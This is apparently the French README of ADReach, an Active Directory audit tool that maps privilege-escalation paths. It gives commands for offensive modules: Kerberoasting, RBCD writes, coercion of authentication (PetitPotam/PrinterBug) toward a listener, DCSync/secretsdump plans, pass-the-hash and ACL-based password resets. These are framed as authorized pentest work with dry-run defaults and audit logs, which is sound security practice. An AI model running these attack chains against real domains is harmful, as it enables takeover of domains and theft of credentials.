# ADReach

**ADReach** est un outil d'audit Active Directory : il collecte les objets LDAP (utilisateurs, groupes, ordinateurs, OUs, GPO), reconstruit les relations d'appartenance et les ACL, puis calcule les chemins d'escalade de privilèges les plus courts vers les objets à forte valeur (`adminCount=1`, groupes privilégiés, comptes intégrés). La collecte et l'énumération sont en lecture seule ; les modules actifs (écritures LDAP, Kerberos, coercition) sont en **dry-run par défaut** et exigent `--confirm --run`.

Créé par **Adegbola N. Léonard Durrell (`d4rkl0rd`)** pour les missions d'audit red team et les évaluations de sécurité interne autorisées.

## Fonctionnalités

- Collecte LDAP en lecture seule (`ldap://` / `ldaps://`, ports 389/636/3268/3269 uniquement).
- Modèle normalisé : utilisateurs, groupes, ordinateurs, OUs, GPO.
- Graphe orienté des relations :
  - appartenance aux groupes (`MemberOf`) ;
  - droits ACL : `GenericAll`, `WriteDACL`, `WriteOwner`, `GenericWrite`, `ForceChangePassword`, `GenericRead` ;
  - délégation (`msDS-AllowedToDelegateTo`) ;
  - contrôle d'accès `GenericAll` sur ordinateurs et utilisateurs.
- Détection des objets à forte valeur (`adminCount=1`, `Domain Admins`, `Enterprise Admins`, `Administrator`, `krbtgt`, etc.).
- Recherche de chemins jusqu'à une profondeur configurable (`--max-depth`).
- Sorties : texte lisible, JSON exploitable et rapport Markdown prêt pour un livrable.
- Export BloodHound-compatible (`ObjectType`, `Properties`, `ACLs`, `MemberOf`).
- Détection des références orphelines (`member` / `memberOf` non résolus).

## Installation

```bash
git clone https://github.com/Durrell-229/ADReach.git
cd ADReach
python3 -m venv .venv && source .venv/bin/activate
pip install -e ".[dev]"
```

## Utilisation

### Collecter un domaine

Le mot de passe est lu depuis `ADREACH_PASSWORD` (recommandé) pour éviter qu'il apparaisse dans l'historique shell :

```bash
export ADREACH_PASSWORD='MotDePasse'
adreach collect \
  --server ldaps://dc01.corp.local \
  --base-dn "DC=corp,DC=local" \
  --username "audit@corp.local" \
  --output corp-data.json
```

### Calculer les chemins depuis un compte

```bash
adreach paths --input corp-data.json --from alice --format human
```

Vers une cible précise, en JSON ou Markdown :

```bash
adreach paths --input corp-data.json --from alice --to "Domain Admins" --max-depth 6 --format json -o report.json
adreach paths --input corp-data.json --from alice --to "Domain Admins" --max-depth 6 --format markdown -o report.md
```

### Exporter vers BloodHound

```bash
adreach export --input corp-data.json --output corp-bloodhound.json
```

### Boîte à outils CTF unifiée (BloodHound, Impacket, NetExec…)

ADReach détecte la boîte à outils AD installée, ingère les exports BloodHound
et génère un plan de commandes prêt à copier (recon → chaîne d'attaque), avec
les alternatives natives ADReach.

```bash
adreach tools                                  # outils détectés (PATH + venv)
adreach tools --format json -o tools.json
adreach import -i corp.zip -o corp-data.json   # ZIP, dossier ou JSON BloodHound.py / SharpHound
adreach paths --input corp.zip --from alice    # .zip BloodHound accepté directement
adreach ctf --target 10.10.10.10 --domain corp.local --username alice --mode recon
adreach ctf --target 10.10.10.10 --domain corp.local --username alice --mode full \
  --listener 10.10.14.5 --interface tun0
```

- `import` mappe utilisateurs, groupes, ordinateurs, OUs, domaines, GPO,
  ACEs (`GenericAll`, `WriteDacl`, `WriteOwner`, `GenericWrite`,
  `ForceChangePassword`, `GenericRead`), délégations et memberships vers le
  modèle ADReach ; les droits BloodHound non couverts sont conservés dans
  `extra.bloodhound_aces` au lieu d'être mal étiquetés.
- `ctf --mode recon` : Nmap, NetExec SMB/LDAP/WinRM, rpcclient, ldapsearch,
  bloodhound-python, import BloodHound, collecte native, kerbrute, chemins.
  `--mode full` ajoute Kerberoast/AS-REP, ADCS, Hashcat (13100/18200),
  Responder, ntlmrelayx, coercition, WinRM, DCSync/secretsdump et
  psexec/wmiexec.
- Sans `--password`, les commandes affichent `"$ADREACH_PASSWORD"` ; avec
  `--hash`, Pass-the-Hash (`-H` / `-hashes`). Les alternatives natives
  (`adreach roast`, `adcs`, `dcsync`) sont listées à côté des outils externes.

## Démo hors ligne

Un domaine d'exemple est fourni dans `examples/sample-domain.json` :

```bash
adreach paths --input examples/sample-domain.json --from alice --format human
```

Sortie attendue : `alice` → `Helpdesk` → `Backup Admin`, puis chemin de deux sauts vers `Domain Admins`.

## TUI (terminal interactif)

`adreach` lancé sans commande dans un TTY ouvre une interface Textual complète
sur fond sombre néon (teal `#2ef2d0`, azur, indigo, magenta) : barre latérale
des outils, formulaire généré depuis le parser argparse, console de sortie
colorée et barre de raccourcis.

```bash
adreach                    # TUI avec animation d'ouverture
adreach tui                # idem, explicite
adreach tui --no-anim      # TUI sans animation
adreach --no-anim          # TUI sans animation
```

- Outils disponibles : Collecter, Chemins, Import BH, Export, Exploit, Roast,
  RBCD, ADCS, Coerce, DCSync, Plan CTF, Outils — chaque champ est construit
  depuis `cli.build_parser()` (types, choix, booléens, champs requis,
  `--password` masqué).
- `Ctrl+R` (ou ▶ Exécuter) lance la commande dans un thread et affiche
  stdout/stderr dans la console ; les erreurs sont capturées sans quitter la TUI.
- `F1` Accueil · `F2` rejouer l'animation · `Ctrl+L` effacer la console ·
  `Ctrl+Q` quitter.
- La TUI exige un TTY (stdin/stdout) ; hors TTY, `adreach tui` renvoie une
  erreur et `adreach` sans argument affiche l'aide CLI.

## Animation de démarrage

Une animation d'ouverture se joue dans le buffer alternatif (ou dans la TUI à
l'entrée) : un cube filaire (six cadres carrés) s'assemble au centre de
l'écran, tourne, puis se contracte vers un verrouillage compact centré (icône
cube, wordmark `ADReach`, tagline et version). Rendu en braille Unicode avec
couleurs 24 bits (repli 256 couleurs).

```bash
adreach                    # TUI + animation
adreach splash             # rejouer l'animation seule
adreach splash --duration 1.2
adreach paths ...          # CLI classique : animation puis sortie
adreach --no-anim ...      # désactiver (ou ADREACH_NO_ANIM=1)
```

L'animation est automatiquement ignorée si la sortie n'est pas un TTY
(pipe, redirection, CI) ou si `TERM=dumb`.

## Architecture

```
adreach/
├── adreach/
│   ├── model.py               # modèle ADObject normalisé
│   ├── collector.py           # collecte LDAP (ldap3)
│   ├── graph.py               # moteur de graphe et règles ACL
│   ├── report.py              # formatage human / JSON / Markdown
│   ├── exploit.py             # planificateur / exécuteur (dry-run, scope, audit)
│   ├── ldap_session.py        # session LDAP lecture/écriture avec write guard
│   ├── security_descriptor.py # parse/build de descripteurs de sécurité (ACL)
│   ├── kerberos.py            # TGT / TGS / AS-REP wire helpers (RFC 4120)
│   ├── roast.py               # Kerberoast, AS-REP roast, targeted kerberoast
│   ├── rbcd.py                # RBCD : plan, écriture, readback, restauration
│   ├── adcs.py                # énumération ADCS et audit ESC1–ESC8
│   ├── coerce.py              # coercition MS-RPRN / MS-EFSRPC / MS-DFSNM
│   ├── dcsync.py              # audit des droits DCSync + plan secretsdump
│   ├── bh_import.py           # import BloodHound (ZIP / dossier / JSON) → modèle ADReach
│   ├── toolkit.py             # détection des outils AD/CTF + plan CTF (recon → attaque)
│   ├── splash.py              # animation d'ouverture (cube braille → lockup centré)
│   ├── tui.py                 # interface Textual néon (formulaires + console)
│   └── cli.py                 # interface CLI
├── examples/
│   └── sample-domain.json
└── tests/
    ├── test_adreach.py
    ├── test_exploit.py
    ├── test_lab_integration.py
    ├── test_security_descriptor.py
    ├── test_security_descriptor_build.py
    ├── test_splash.py
    ├── test_toolkit.py
    ├── test_tui.py
    └── test_v04.py
```

## Tests

```bash
pytest
```

## Module d'exploitation (encadré)

Le module `exploit` transforme un chemin calculé en actions concrètes. Il est conçu pour un usage en mission autorisée, avec plusieurs garde-fous :

```bash
# 1) Planification uniquement (dry-run, aucune écriture LDAP)
adreach exploit --input corp-data.json --from alice --base-dn "DC=corp,DC=local"

# 2) Exécution confirmée et scopée
export ADREACH_PASSWORD='MotDePasseAdminCollecte'
adreach exploit --input corp-data.json --from alice \
  --server ldaps://dc01.corp.local \
  --base-dn "DC=corp,DC=local" \
  --username "audit@corp.local" \
  --new-password 'NouveauMotDePasse!2026' \
  --confirm --run --operator "audit-2026-01" \
  --audit-log audit-exploit.json
```

Garde-fous :

- **dry-run par défaut** : sans `--confirm --run`, seules les actions planifiées sont affichées ;
- **scope guard** : la source, chaque objet intermédiaire et la cible doivent être dans le `--base-dn` autorisé ;
- **write guard** : la session LDAP est ouverte en lecture seule sauf explicite `--confirm --run` ;
- **validation des entrées** : mots de passe, SPN et DNs filtrés avant construction des requêtes LDAP ;
- **journal d'audit** : chaque tentative est enregistrée (horodatage, opérateur, action, résultat).

Actions prises en charge :

- appartenance de groupe ;
- `ForceChangePassword` (reset de mot de passe) ;
- `GenericWrite` / `GenericAll` (SPN ou reset de mot de passe sur utilisateur) ;
- `WriteOwner` : prise de propriété de la cible (reconstruction du `nTSecurityDescriptor` avec le SID de l'opérateur, `--actor-sid` requis) ;
- `WriteDACL` : ajout d'une ACE sur la cible (propriété prise au préalable si nécessaire, droit configurable via `--right`, défaut `GENERIC_ALL`) ;
- lecture d'attributs ;
- délégation Kerberos : **plan généré** (`--delegation-target <spn>`) avec la commande `impacket-getST` exacte à exécuter manuellement — aucun ticket n'est demandé par ADReach.

Les modifications d'ACL (`WriteOwner` / `WriteDACL`) sauvegardent le descripteur original dans `executor.backups` et sont journalisées dans l'audit. Exemple :

```bash
adreach exploit --input corp-data.json --from reader --base-dn "DC=corp,DC=local" \
  --server ldaps://dc01.corp.local --username "reader@corp.local" \
  --actor-sid "S-1-5-21-...-1105" --right GENERIC_ALL \
  --confirm --run --operator "audit-2026-01" --audit-log audit-exploit.json
```

## Chaîne d'attaque AD (v0.4.0)

Les modules v0.4 couvrent la chaîne d'attaque Active Directory post-compromission initiale. Chacun conserve le modèle de sécurité : **dry-run par défaut**, `--confirm --run` requis pour toute action active, scope guard sur `--base-dn`, write guard LDAP, validation des entrées et journal d'audit JSON (`--audit-log`).

### Kerberoast / AS-REP roast / targeted kerberoast

```bash
# Énumération + TGS-REQ (Kerberoasting) — lecture seule côté LDAP
adreach roast --mode kerberoast --server ldaps://dc01.corp.local \
  --base-dn "DC=corp,DC=local" --username "audit@corp.local" \
  --kdc dc01.corp.local --output kerberoast.json

# AS-REP roasting (AS-REQ sans pré-authentification)
adreach roast --mode asreproast --server ldaps://dc01.corp.local \
  --base-dn "DC=corp,DC=local" --username "audit@corp.local" --kdc dc01.corp.local

# Targeted kerberoast : ajoute un SPN temporaire (GenericWrite/GenericAll),
# demande le TGS, puis retire systématiquement le SPN (même en cas d'échec)
adreach roast --mode targeted --target svc-user --spn "HTTP/svc-user.corp.local" \
  --server ldaps://dc01.corp.local --base-dn "DC=corp,DC=local" \
  --username "audit@corp.local" --kdc dc01.corp.local \
  --confirm --run --operator "audit-2026-01" --audit-log audit-roast.json
```

Les hashes sont émis au format hashcat / John (`$krb5tgs$18$...`, `$krb5asrep$...`) ; aucun cassage n'est effectué par ADReach.

### RBCD (Resource-Based Constrained Delegation)

```bash
# Plan + écriture de msDS-AllowedToActOnBehalfOfOtherIdentity (dry-run par défaut)
adreach rbcd --target WIN01 --attacker 'ATTACKER$' \
  --server ldaps://dc01.corp.local --base-dn "DC=corp,DC=local" \
  --username "audit@corp.local" --kdc dc01.corp.local \
  --confirm --run --operator "audit-2026-01" --audit-log audit-rbcd.json

# Restauration de l'état précédent (backup base64 émis par le run ou suppression)
adreach rbcd --target WIN01 --restore --backup-b64 '<base64>' \
  --server ldaps://dc01.corp.local --base-dn "DC=corp,DC=local" \
  --username "audit@corp.local" --confirm --run
```

Le plan émet les commandes exactes `impacket-getST` (S4U2Self/S4U2Proxy) et `impacket-secretsdump` ; ADReach ne demande pas les tickets lui-même. Note : Samba AD rejette l'écriture de cet attribut hors compte système (`constraintViolation`), un DC Windows est requis pour l'écriture live.

### ADCS — audit ESC1 à ESC8

```bash
adreach adcs --server ldaps://dc01.corp.local --base-dn "DC=corp,DC=local" \
  --username "audit@corp.local" --actor "lowpriv@corp.local" \
  --format human -o adcs-report.json
```

Énumération en lecture seule des objets `pKIEnrollmentService` (CA) et `pKICertificateTemplate` : détection ESC1 (enrollee supplies subject + client-auth EKU + enrollment sans approbation), ESC2 (any-purpose / pas d'EKU), ESC3 (Certificate Request Agent), ESC4 (ACL template inscriptible), ESC5 (ACL objet PKI/CA), ESC6 (`EDITF_ATTRIBUTESUBJECTALTNAME2`), ESC7 (`ManageCA` / `ManageCertificates`), ESC8 (relay NTLM vers `/certsrv/`). Chaque constat porte la commande `certipy` / `impacket-ntlmrelayx.py` correspondante. Un domaine sans CA (ex. Samba) produit un rapport vide propre.

### Coercition d'authentification (MS-RPRN / MS-EFSRPC / MS-DFSNM)

```bash
# Dry-run : affiche les appels qui seraient envoyés
adreach coerce --target dc01.corp.local --listener 10.10.14.5 --method all \
  --server ldaps://dc01.corp.local --base-dn "DC=corp,DC=local" \
  --username "audit@corp.local"

# Envoi réel (API NDR custom pour EFSRPC/PetitPotam et DFSCoerce, impacket rprn pour PrinterBug)
adreach coerce --target dc01.corp.local --listener 10.10.14.5 --method efsrpc \
  --scope-host dc01.corp.local --username "audit@corp.local" \
  --password "$ADREACH_PASSWORD" --domain CORP.LOCAL --confirm --run \
  --operator "audit-2026-01" --audit-log audit-coerce.json
```

La cible doit être explicitement autorisée (`--scope-host`, répétable) ou résolue à un objet ordinateur à l'intérieur du `--base-dn` via LDAP. Les pipes SMB (`\PIPE\spoolss`, `\PIPE\lsarpc`, `\PIPE\efsrpc`, `\PIPE\netdfs`) nécessitent SMB 445 accessible sur la cible.

### DCSync — audit des droits de réplication

```bash
adreach dcsync --server ldaps://dc01.corp.local --base-dn "DC=corp,DC=local" \
  --username "audit@corp.local" --actor "Administrator" --kdc dc01.corp.local
```

Analyse le `nTSecurityDescriptor` de l'objet domaine et les `tokenGroups` de l'acteur (recherche BASE) pour vérifier `DS-Replication-Get-Changes`, `DS-Replication-Get-Changes-All` et `Get-Changes-In-Filtered-Set`. Si les droits sont réunis, émet la commande `impacket-secretsdump` ; l'exécution réelle n'a lieu qu'avec `--confirm --run` et un mot de passe/hash valide. Un compte sans droit de lecture sur le descripteur de sécurité du domaine reçoit une erreur explicite (pas de faux négatif silencieux).

## Lab de test

Un serveur LDAP de laboratoire en Python pur (`lab/samba_ad_standalone.py`) reproduit un mini-domaine AD avec ACL pour tester toute la chaîne sans DC réel :

```bash
bash lab/run_lab_test.sh
```

Le script démarre le serveur sur `127.0.0.1:1389`, lance les tests unitaires et d'intégration, puis exécute `collect`, `paths`, `exploit` en dry-run et `exploit --confirm --run` avec journal d'audit.

Script complémentaire (optionnel) pour un vrai Samba AD dans Docker : `lab/lab_setup.sh`.

## Règles d'usage

ADReach est destiné **exclusivement** aux audits disposant d'une autorisation écrite préalable (périmètre, dates, comptes fournis par le client). La collecte, `paths`, `export`, `adcs` et `dcsync` sont en lecture seule ; `exploit`, `roast --mode targeted`, `rbcd` et `coerce` n'agissent qu'avec `--confirm --run` dans le périmètre `--base-dn` / `--scope-host` autorisé, et chaque action est journalisée.

## Licence

MIT — voir `LICENSE`.
